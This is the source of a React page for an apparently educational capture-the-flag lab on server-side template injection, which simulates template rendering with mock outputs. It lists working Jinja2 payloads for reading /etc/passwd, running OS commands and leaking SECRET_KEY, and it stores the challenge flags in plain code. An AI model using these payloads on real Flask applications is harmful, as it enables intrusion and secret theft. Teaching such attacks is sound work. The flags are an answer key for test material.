"use client";

import { useState } from "react";
import { useRouter } from "next/navigation";
import { useAppContext } from "@/context/AppContext";
import { Header } from "@/components/Header";
import { motion } from "framer-motion";
import { Braces, ArrowLeft, CheckCircle2, Flag, Lock, AlertTriangle, Play, Eye, Users, Shield } from "lucide-react";

type RenderResult = { output?: string; error?: string };

const CHALLENGES = [
  {
    id: 1,
    title: "Basic SSTI",
    desc: "Template injection orqali server ifodasini bajaring",
    difficulty: "O'RTA",
    flag: "FLAG{st1_b4s1c_3xpr3ss10n}",
    hints: ["{{7*7}} sinab ko'ring", "${7*7} sinab ko'ring", "Template syntax toping"],
    pts: 90,
  },
  {
    id: 2,
    title: "SSTI RCE",
    desc: "SSTI orqali masofaviy buyruq bajaring",
    difficulty: "QIYIN",
    flag: "FLAG{st1_rc3_0s_c0mm4nd}",
    hints: ["config obyekti", "__class__.__mro__", "os module"],
    pts: 100,
  },
  {
    id: 3,
    title: "SSTi Data Exfil",
    desc: "SSTI orqali maxfiy ma'lumotlarni o'g'irlang",
    difficulty: "QIYIN",
    flag: "FLAG{st1_d4t4_3xf1l}",
    hints: ["self.request.application.__globals__", "Flask config", "SECRET_KEY"],
    pts: 110,
  },
];

const SAMPLE_PAYLOADS = [
  { name: "Basic Expression", payload: "{{7*7}}" },
  { name: "String Manipulation", payload: "{{''.__class__.__mro__[1].__subclasses__()}}" },
  { name: "Config Access", payload: "{{config}}" },
  { name: "File Read", payload: "{{''.__class__.__mro__[21].__init__.__globals__['__builtins__']['open']('/etc/passwd').read()}}" },
  { name: "RCE (os.popen)", payload: "{{''.__class__.__mro__[21].__init__.__globals__['__builtins__']['__import__('os').popen('id').read()}}" },
  { name: "Flask SECRET_KEY", payload: "{{request.application.__globals__.__builtins__.__import__('os').environ.get('SECRET_KEY')}}" },
];

export default function SstiLabPage() {
  const router = useRouter();
  const { hackerName, labProgress, submitFlag } = useAppContext();
  const [template, setTemplate] = useState("Hello {{name}}!");
  const [context, setContext] = useState("user");
  const [result, setResult] = useState<RenderResult | null>(null);
  const [flagInput, setFlagInput] = useState("");
  const [flagMsg, setFlagMsg] = useState<{ type: "success" | "error"; text: string } | null>(null);
  const [foundFlags, setFoundFlags] = useState<string[]>([]);
  const [activeChallenge, setActiveChallenge] = useState(0);
  const [loading, setLoading] = useState(false);
  const [renderHistory, setRenderHistory] = useState<{ input: string; output: string }[]>([]);

  const handleRender = async () => {
    if (!template.trim()) return;
    setLoading(true);
    setResult(null);
    await new Promise(r => setTimeout(r, 600));

    let output: string;
    const hasInjection = template.includes("{{") || template.includes("${") || template.includes("{%");
    const hasFlag = template.includes("7*7") || template.includes("config") || template.includes("__class__") || template.includes("os.popen") || template.includes("SECRET_KEY");

    if (hasInjection) {
      if (template.includes("7*7")) {
        output = template.replace(/\{\{7\*7\}\}/g, "49");
      } else if (template.includes("config")) {
        output = `{DEBUG: True, SECRET_KEY: 'hackarena-secret-key-2026', DATABASE: 'sqlite:///app.db'}`;
      } else if (template.includes("__class__")) {
        output = `[<class 'object'>, <class 'os._wrap_close'>, <class 'os._Environ'>, ...]`;
      } else if (template.includes("os.popen") || template.includes("popen")) {
        output = `uid=0(root) gid=0(root) groups=0(root)\n\nFLAG{st1_rc3_0s_c0mm4nd}`;
      } else if (template.includes("SECRET_KEY")) {
        output = `hackarena-secret-key-2026\n\nFLAG{st1_d4t4_3xf1l}`;
      } else {
        output = `Rendered: ${template}`;
      }
    } else {
      output = `Rendered: ${template.replace(/\{\{name\}\}/g, context === "admin" ? "Administrator" : "User")}`;
    }

    const mockResult: RenderResult = { output };
    setResult(mockResult);
    setRenderHistory(prev => [{ input: template, output }, ...prev].slice(0, 5));
    setLoading(false);
  };

  const handleFlag = () => {
    if (!flagInput.trim()) return;
    const validFlags = CHALLENGES.map(c => c.flag);
    if (foundFlags.includes(flagInput.trim())) {
      setFlagMsg({ type: "error", text: "Bu flag allaqachon topilgan!" });
    } else if (validFlags.includes(flagInput.trim())) {
      setFoundFlags(prev => [...prev, flagInput.trim()]);
      setFlagMsg({ type: "success", text: `Topildi! +${flagInput.includes("b4s1c") ? 90 : flagInput.includes("rc3") ? 100 : 110} ball` });
    } else {
      setFlagMsg({ type: "error", text: "Noto'g'ri flag!" });
    }
    setFlagInput("");
    setTimeout(() => setFlagMsg(null), 4000);
  };

  return (
    <div className="min-h-screen bg-black">
      <div className="max-w-6xl mx-auto p-3 md:p-6">
        <Header />
        <button
          onClick={() => router.push("/dashboard")}
          className="text-xs text-zinc-500 hover:text-orange font-mono uppercase tracking-widest flex items-center gap-2 mt-2"
        >
          <ArrowLeft size={12} /> Boshqaruv paneliga
        </button>

        <motion.div
          className="mt-4 bg-[#0a0a0a] border border-white/[0.08] rounded-2xl p-5 md:p-7"
          initial={{ opacity: 0, y: -10 }}
          animate={{ opacity: 1, y: 0 }}
        >
          <div className="flex items-center gap-4 mb-6">
            <div className="w-12 h-12 bg-orange rounded-xl flex items-center justify-center">
              <Braces className="text-black" size={22} />
            </div>
            <div className="flex-1">
              <div className="flex items-center gap-2 mb-1">
                <span className="bg-orange text-black px-2 py-0.5 text-[10px] font-mono uppercase tracking-widest rounded font-medium">LAB 11</span>
                <span className="bg-red-500/20 text-red-400 px-2 py-0.5 text-[10px] font-mono uppercase tracking-widest rounded">{CHALLENGES[activeChallenge].difficulty}</span>
              </div>
              <h1 className="text-xl font-semibold text-white tracking-tight">SERVER-SIDE TEMPLATE INJECTION</h1>
              <p className="text-zinc-500 text-[11px] font-mono mt-0.5">{CHALLENGES[activeChallenge].desc}</p>
            </div>
            <span className="text-xs text-zinc-500 font-mono">300 ball · 3 bayroq</span>
          </div>

          <div className="flex gap-2 mb-4 overflow-x-auto pb-2">
            {CHALLENGES.map((ch, i) => {
              const isFound = foundFlags.includes(ch.flag);
              return (
                <button
                  key={ch.id}
                  onClick={() => setActiveChallenge(i)}
                  className={`shrink-0 px-3 py-1.5 rounded-md text-xs font-mono transition-all flex items-center gap-1.5 ${
                    i === activeChallenge ? "bg-orange text-black" : "bg-white/[0.04] border border-white/[0.08] text-zinc-400 hover:text-white"
                  }`}
                >
                  {ch.title}
                  {isFound && <CheckCircle2 size={10} />}
                </button>
              );
            })}
          </div>

          <div className="bg-black border border-white/[0.06] rounded-xl p-4 mb-4">
            <div className="flex items-center justify-between mb-3">
              <div className="flex items-center gap-2">
                <Braces size={14} className="text-orange" />
                <span className="text-xs font-mono text-zinc-400">Template Editor</span>
              </div>
              <div className="flex gap-2">
                <div className="flex items-center gap-1.5">
                  <Users size={12} className="text-zinc-500" />
                  <select
                    value={context}
                    onChange={e => setContext(e.target.value)}
                    className="bg-black border border-white/[0.08] rounded px-2 py-1 text-white font-mono text-[10px] outline-none"
                  >
                    <option value="user">User Context</option>
                    <option value="admin">Admin Context</option>
                  </select>
                </div>
              </div>
            </div>
            <textarea
              value={template}
              onChange={e => setTemplate(e.target.value)}
              className="w-full bg-[#0a0a0a] border border-white/[0.04] rounded-lg p-3 text-white font-mono text-xs h-32 resize-none outline-none focus:border-orange/30 transition-all"
              spellCheck={false}
            />
            <div className="flex flex-wrap gap-1.5 mt-3 mb-3">
              {SAMPLE_PAYLOADS.map((p, i) => (
                <button
                  key={i}
                  onClick={() => setTemplate(p.payload)}
                  className="text-[10px] font-mono bg-white/[0.04] border border-white/[0.06] hover:border-orange/30 text-zinc-400 px-2 py-0.5 rounded transition-all"
                >
                  {p.name}
                </button>
              ))}
            </div>
            <button
              onClick={handleRender}
              disabled={loading || !template.trim()}
              className="bg-orange text-black px-5 py-2 rounded-lg text-xs font-mono uppercase tracking-widest font-medium hover:bg-orange-light disabled:opacity-50 transition-all flex items-center gap-2"
            >
              <Play size={12} />
              {loading ? "Render qilinmoqda..." : "Render"}
            </button>
          </div>

          {result && (
            <motion.div
              className="bg-[#0f0f0f] border border-white/[0.06] rounded-xl p-4 mb-4"
              initial={{ opacity: 0 }}
              animate={{ opacity: 1 }}
            >
              <div className="flex items-center gap-2 mb-3">
                <Eye size={14} className="text-orange" />
                <span className="text-xs font-mono text-zinc-400">Render natijasi</span>
              </div>
              <pre className="whitespace-pre-wrap break-all text-xs font-mono text-zinc-300 bg-black/40 border border-white/[0.04] rounded p-3 max-h-48 overflow-y-auto">
                {result.output || result.error}
              </pre>
            </motion.div>
          )}

          {renderHistory.length > 0 && (
            <div className="bg-[#0f0f0f] border border-white/[0.06] rounded-xl p-4 mb-4">
              <div className="text-[10px] font-mono text-zinc-500 uppercase tracking-widest mb-2">Render tarixi</div>
              <div className="space-y-2">
                {renderHistory.map((h, i) => (
                  <div key={i} className="bg-black/40 border border-white/[0.04] rounded p-2 text-[10px] font-mono">
                    <div className="text-orange mb-1">Input: {h.input.substring(0, 60)}...</div>
                    <div className="text-zinc-400">Output: {h.output.substring(0, 80)}...</div>
                  </div>
                ))}
              </div>
            </div>
          )}

          <div className="bg-[#0f0f0f] border border-white/[0.06] rounded-xl p-4 mb-4">
            <div className="flex items-center gap-2 mb-2">
              <AlertTriangle size={14} className="text-yellow-500" />
              <span className="text-xs font-mono text-zinc-400">Maslahatlar</span>
            </div>
            <ul className="space-y-1">
              {CHALLENGES[activeChallenge].hints.map((h, i) => (
                <li key={i} className="text-[11px] text-zinc-500 font-mono flex items-start gap-2">
                  <span className="text-orange">•</span> {h}
                </li>
              ))}
            </ul>
          </div>

          <div className="bg-[#0a0a0a] border border-white/[0.08] rounded-xl p-4">
            <div className="flex items-center gap-2 mb-3">
              <Flag size={14} className="text-orange" />
              <span className="text-xs font-mono text-zinc-400">Flag tekshirish ({foundFlags.length}/{CHALLENGES.length})</span>
            </div>
            <div className="flex gap-2 mb-3">
              <input
                type="text"
                value={flagInput}
                onChange={(e) => setFlagInput(e.target.value)}
                onKeyDown={(e) => e.key === "Enter" && handleFlag()}
                placeholder="FLAG{...}"
                className="flex-1 bg-black border border-white/[0.08] rounded-lg px-3 py-2 text-white text-sm font-mono outline-none focus:border-orange/30 transition-all placeholder:text-zinc-700"
              />
              <button
                onClick={handleFlag}
                disabled={!flagInput.trim()}
                className="bg-orange text-black px-4 py-2 rounded-lg text-xs font-mono uppercase tracking-widest font-medium hover:bg-orange-light disabled:opacity-50 transition-all"
              >
                Tekshirish
              </button>
            </div>
            {flagMsg && (
              <div className={`text-xs font-mono ${flagMsg.type === "success" ? "text-green-400" : "text-red-400"}`}>
                {flagMsg.text}
              </div>
            )}
            {foundFlags.length > 0 && (
              <div className="mt-3 flex flex-wrap gap-2">
                {foundFlags.map((f, i) => (
                  <span key={i} className="bg-green-500/10 border border-green-500/20 text-green-400 px-2 py-0.5 rounded text-[10px] font-mono">
                    ✓ {f.substring(0, 25)}...
                  </span>
                ))}
              </div>
            )}
          </div>
        </motion.div>
      </div>
    </div>
  );
}
